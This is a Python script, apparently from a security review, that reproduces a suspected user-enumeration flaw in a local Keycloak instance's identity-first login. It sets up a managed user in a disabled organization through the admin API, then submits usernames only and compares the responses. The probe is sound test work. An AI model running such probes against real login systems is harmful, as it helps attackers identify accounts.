"""QS-3, candidato propio D3:X18: ¿el login revela el estado de una cuenta antes de pedir la contraseña?

    python quality/qs-3/x18.py <carpeta>

Exploit reproducible (no basta el reporte de una herramienta, PDF §3.3). Preparación por la API admin:
un usuario nuevo, miembro GESTIONADO de una organización nueva que luego se DESHABILITA.
Luego, como un atacante sin contraseña, se escribe solo el nombre de usuario en el primer paso del login
(identity-first, con Organizations activo) para tres clases de usuario:
  inexistente · habilitado (miembro-00200) · gestionado de una organización deshabilitada
Confirmado si la página de la tercera clase se distingue de la del usuario inexistente (otro mensaje, o no
pide la contraseña). Se guarda el HTML de cada respuesta. Exit: 0 no se distingue · 1 confirmado · 3 sin sistema.
"""
import base64
import hashlib
import html
import json
import re
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
BASE = "http://localhost:28080"
ADMIN = f"{BASE}/admin/realms/team-f"
sufijo = secrets.token_hex(4)
out = Path(sys.argv[1])
out.mkdir(parents=True, exist_ok=True)


def admin_token():
    datos = urllib.parse.urlencode({"client_id": "admin-cli", "grant_type": "password",
                                    "username": "admin", "password": "admin"}).encode()
    with urllib.request.urlopen(f"{BASE}/realms/master/protocol/openid-connect/token", datos, timeout=10) as r:
        return json.load(r)["access_token"]


def admin(metodo, ruta, cuerpo=None):
    req = urllib.request.Request(f"{ADMIN}{ruta}", method=metodo,
                                 data=None if cuerpo is None else json.dumps(cuerpo).encode(),
                                 headers={"Authorization": f"Bearer {TOKEN}", "Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=10) as r:
        texto = r.read().decode()
        return r.headers.get("Location", ""), (json.loads(texto) if texto else None)


def primer_paso(usuario):
    """Abre el login del realm como un navegador nuevo y envía SOLO el nombre de usuario.

    Las cookies de la sesión de login se reenvían a mano: Keycloak las marca Secure/SameSite=None y el
    CookieJar de Python no las devuelve por http, con lo que Keycloak respondía "Restart login cookie not
    found" (primera corrida, results/qs-3/20261215-103121-herramientas: las 3 clases daban esa página).
    """
    verificador = secrets.token_urlsafe(48)
    reto = base64.urlsafe_b64encode(hashlib.sha256(verificador.encode()).digest()).rstrip(b"=").decode()
    url = f"{BASE}/realms/team-f/protocol/openid-connect/auth?" + urllib.parse.urlencode({
        "client_id": "account-console", "redirect_uri": f"{BASE}/realms/team-f/account/",
        "response_type": "code", "scope": "openid", "code_challenge": reto, "code_challenge_method": "S256"})
    r = urllib.request.urlopen(url, timeout=10)
    cookies = "; ".join(c.split(";", 1)[0] for c in (r.headers.get_all("Set-Cookie") or []))
    pagina = r.read().decode()
    accion = re.search(r'<form[^>]*\baction="([^"]+)"', pagina)
    if not accion:
        raise RuntimeError("no se encontró el formulario de login")
    envio = urllib.request.Request(html.unescape(accion.group(1)), headers={"Cookie": cookies},
                                   data=urllib.parse.urlencode({"username": usuario}).encode())
    try:
        r = urllib.request.urlopen(envio, timeout=10)
        codigo, texto = r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        codigo, texto = e.code, e.read().decode()
    visible = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", re.sub(r"(?s)<(script|style).*?</\1>", "", texto)))
    return {"codigo": codigo,
            "pide_contrasena": bool(re.search(r'name="password"', texto)),
            "revela_deshabilitada": "account is disabled" in texto.lower(),
            "texto_visible": html.unescape(visible).strip()[:400]}, texto


try:
    TOKEN = admin_token()
except Exception as e:
    print(f"X18: INCONCLUSO (sin sistema: {e})")
    sys.exit(3)

usuario = f"x18-gestionado-{sufijo}"
loc, _ = admin("POST", "/users", {"username": usuario, "email": f"{usuario}@x18-{sufijo}.test", "enabled": True,
                                  "credentials": [{"type": "password", "value": "Secreta-123", "temporary": False}]})
user_id = loc.rstrip("/").rsplit("/", 1)[-1]
loc, _ = admin("POST", "/organizations", {"name": f"x18-{sufijo}", "alias": f"x18-{sufijo}",
                                           "domains": [{"name": f"x18-{sufijo}.test"}]})
org_id = loc.rstrip("/").rsplit("/", 1)[-1]
admin("POST", f"/organizations/{org_id}/members", user_id)
admin("PUT", f"/organizations/{org_id}/members/{user_id}/membership-type", "MANAGED")
_, org = admin("GET", f"/organizations/{org_id}")
org["enabled"] = False
admin("PUT", f"/organizations/{org_id}", org)
_, org = admin("GET", f"/organizations/{org_id}")
preparacion = f"organización x18-{sufijo} habilitada={org['enabled']}; {usuario} miembro MANAGED"

clases = {"inexistente": f"no-existe-{sufijo}", "habilitado": "miembro-00200", "gestionado_org_deshabilitada": usuario}
obs = {}
for clase, nombre in clases.items():
    obs[clase], pagina = primer_paso(nombre)
    obs[clase]["usuario"] = nombre
    (out / f"x18-{clase}.html").write_text(pagina, encoding="utf-8")

if any("cookie not found" in o["texto_visible"].lower() for o in obs.values()) or \
        not any(o["pide_contrasena"] or o["revela_deshabilitada"] for o in obs.values()):
    (out / "x18.json").write_text(json.dumps({"preparacion": preparacion, "observado": obs}, ensure_ascii=False,
                                             indent=1) + "\n", encoding="utf-8")
    print("X18: INCONCLUSO (la sonda no llegó al segundo paso del login; ver x18.json)")
    sys.exit(3)

ref, sospechoso = obs["inexistente"], obs["gestionado_org_deshabilitada"]
distinguible = (sospechoso["revela_deshabilitada"] != ref["revela_deshabilitada"]
                or sospechoso["pide_contrasena"] != ref["pide_contrasena"])
(out / "x18.json").write_text(json.dumps({"preparacion": preparacion, "observado": obs}, ensure_ascii=False,
                                         indent=1) + "\n", encoding="utf-8")
lineas = [f"preparación: {preparacion}"] + [
    f"{c}: código {o['codigo']}; pide contraseña: {'sí' if o['pide_contrasena'] else 'no'}; "
    f"revela 'Account is disabled': {'sí' if o['revela_deshabilitada'] else 'no'}" for c, o in obs.items()]
lineas.append("X18: CONFIRMADO (sin contraseña, el gestionado de una organización deshabilitada se distingue "
              "del usuario inexistente)" if distinguible else "X18: NO SE REPRODUCE")
texto = "\n".join(lineas) + "\n"
(out / "x18.txt").write_text(texto, encoding="utf-8")
print(texto, end="")
sys.exit(1 if distinguible else 0)
